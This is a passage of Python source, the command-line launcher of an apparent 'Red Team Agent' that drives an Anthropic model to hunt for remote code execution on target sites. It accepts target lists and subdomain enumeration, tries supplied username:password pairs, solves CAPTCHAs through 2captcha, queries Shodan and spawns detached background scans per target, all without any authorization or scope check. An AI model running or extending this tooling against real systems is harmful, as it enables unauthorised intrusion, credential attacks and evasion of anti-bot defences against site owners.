    parser = argparse.ArgumentParser(
        description="Red Team Agent v3 — autonomous RCE path discovery",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Scanning modes:\n"
            "  Single URL    : python red_team_agent.py https://target.com\n"
            "  Auto subs     : python red_team_agent.py target.com --enum-subs\n"
            "  Target list   : python red_team_agent.py --targets a.t.com,b.t.com,c.t.com\n"
            "\nAuth options:\n"
            "  With creds    : python red_team_agent.py https://t.com --creds admin:password\n"
            "  Creds file    : python red_team_agent.py https://t.com --creds-file creds.txt\n"
            "  2captcha key  : python red_team_agent.py https://t.com --captcha-key API_KEY\n"
            "\nOther options:\n"
            "  Background    : python red_team_agent.py https://t.com -b\n"
            "  Custom log    : python red_team_agent.py https://t.com -b --log /tmp/rt.log\n"
        ),
    )
    parser.add_argument("target", nargs="?", default="",
                        help="Primary target URL or domain (omit if using --targets)")
    parser.add_argument("-b", "--background", action="store_true", help="Run in background (detached)")
    parser.add_argument("--log",    default=None, help="Log file path (auto-named if omitted)")
    parser.add_argument("--targets", default=None,
                        help="Comma-separated target URLs/domains to scan sequentially")
    parser.add_argument("--enum-subs", action="store_true",
                        help="Auto-enumerate subdomains for the primary target and scan all")
    parser.add_argument("--creds",   default="",
                        help="Credential(s) to try: user:pass  or  user1:p1,user2:p2")
    parser.add_argument("--creds-file", default="",
                        help="Path to file with one user:pass per line")
    parser.add_argument("--captcha-key", default="",
                        help="2captcha.com API key for reCAPTCHA / hCaptcha solving")
    parser.add_argument("--shodan-key", default="",
                        help="Shodan API key (or set env var: export SHODAN_API_KEY=<key>)")
    args = parser.parse_args()

    if not os.environ.get("ANTHROPIC_API_KEY"):
        log("[!] ANTHROPIC_API_KEY is not set.")
        log("    Windows : $env:ANTHROPIC_API_KEY = 'sk-ant-...'")
        log("    Linux   : export ANTHROPIC_API_KEY=sk-ant-...")
        sys.exit(1)

    # Apply keys globally
    if args.captcha_key:
        CAPTCHA_API_KEY = args.captcha_key
    if args.shodan_key:
        SHODAN_API_KEY = args.shodan_key

    # Load credentials
    creds = load_creds(args.creds, args.creds_file)
    if creds:
        log(c(f"[*] Loaded {len(creds)} credential pair(s)", "cyan"))
    else:
        log(c("[*] No credentials provided — proceeding unauthenticated", "dim"))

    # Build target list
    all_targets = []
    if args.target:
        all_targets.append(args.target)
    if args.targets:
        all_targets += [t.strip() for t in args.targets.split(",") if t.strip()]

    if not all_targets:
        parser.error("Provide a target URL as positional arg or use --targets.")

    # --enum-subs: enumerate subdomains of the primary target
    if args.enum_subs:
        primary = all_targets[0]
        domain = urlparse(primary if "://" in primary else "http://" + primary).netloc or primary
        domain = domain.split(":")[0]
        subs = enumerate_subdomains(domain)
        # Build full URLs for each sub
        scheme = "https" if primary.startswith("https") else "http"
        sub_urls = [f"{scheme}://{s}" for s in subs if s != domain]
        if sub_urls:
            log(c(f"[*] Adding {len(sub_urls)} subdomains to target list", "cyan"))
            all_targets = [primary] + sub_urls
        else:
            log(c("[*] No additional subdomains found; scanning primary only", "yellow"))

    script_dir = os.path.dirname(os.path.abspath(__file__))
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")

    def _log_path(url: str) -> str:
        p = urlparse(url if "://" in url else "http://" + url)
        h = (p.netloc or "target").replace(":", "_")
        return os.path.join(script_dir, f"rt_{h}_{ts}.log")

    # Background mode: launch one detached process per target
    if args.background:
        extra = []
        if args.creds:       extra += ["--creds", args.creds]
        if args.creds_file:  extra += ["--creds-file", args.creds_file]
        if args.captcha_key: extra += ["--captcha-key", args.captcha_key]
        for tgt in all_targets:
            lf = args.log if (len(all_targets) == 1 and args.log) else _log_path(tgt)
            cmd = [sys.executable, os.path.abspath(__file__), tgt, "--log", lf] + extra
            kw = {"stdout": open(lf, "w"), "stderr": subprocess.STDOUT, "stdin": subprocess.DEVNULL}
            if sys.platform == "win32":
                kw["creationflags"] = subprocess.DETACHED_PROCESS | subprocess.CREATE_NEW_PROCESS_GROUP
            else:
                kw["start_new_session"] = True
            proc = subprocess.Popen(cmd, **kw)
            watch = f"Get-Content '{lf}' -Wait" if sys.platform == "win32" else f"tail -f {lf}"
            log(c(f"  [bg] pid={proc.pid}  target={tgt}  log={lf}  watch: {watch}", "cyan"))
        sys.exit(0)

    # Subprocess mode: redirect stdout/stderr to log file
    if args.log and not args.background:
        log_fh = open(args.log, "w", buffering=1, encoding="utf-8")
        sys.stdout = log_fh
        sys.stderr = log_fh
        USE_COLOR = False

    # Run all targets sequentially
    total_cost = 0.0
    for idx, tgt in enumerate(all_targets):
        # Reset per-target state
        findings.clear()
        _resp_cache.clear()
        for k in list(_state.keys()):
            _state[k] = [] if isinstance(_state[k], list) else (
                "initial_recon" if k == "strategy" else ""
            )

        if len(all_targets) > 1:
            log(c(f"\n{'═'*70}", "cyan"))
            log(c(f"  TARGET {idx+1}/{len(all_targets)}: {tgt}", "cyan"))
            log(c(f"{'═'*70}", "cyan"))

        _, _, cost = run_agent(tgt, creds=creds)
        total_cost += cost

    if len(all_targets) > 1:
        session_cost = (_session_in_tok * INPUT_COST_PER_M + _session_out_tok * OUTPUT_COST_PER_M) / 1_000_000
        log(c(f"\n{'═'*70}", "cyan"))
        log(c(f"  ENGAGEMENT COMPLETE — {len(all_targets)} targets", "cyan"))
        log(c(f"  Total tokens : {_session_in_tok:,} in / {_session_out_tok:,} out", "cyan"))
        log(c(f"  Total cost   : ${session_cost:.4f} USD", "cyan"))
        log(c(f"{'═'*70}", "cyan"))
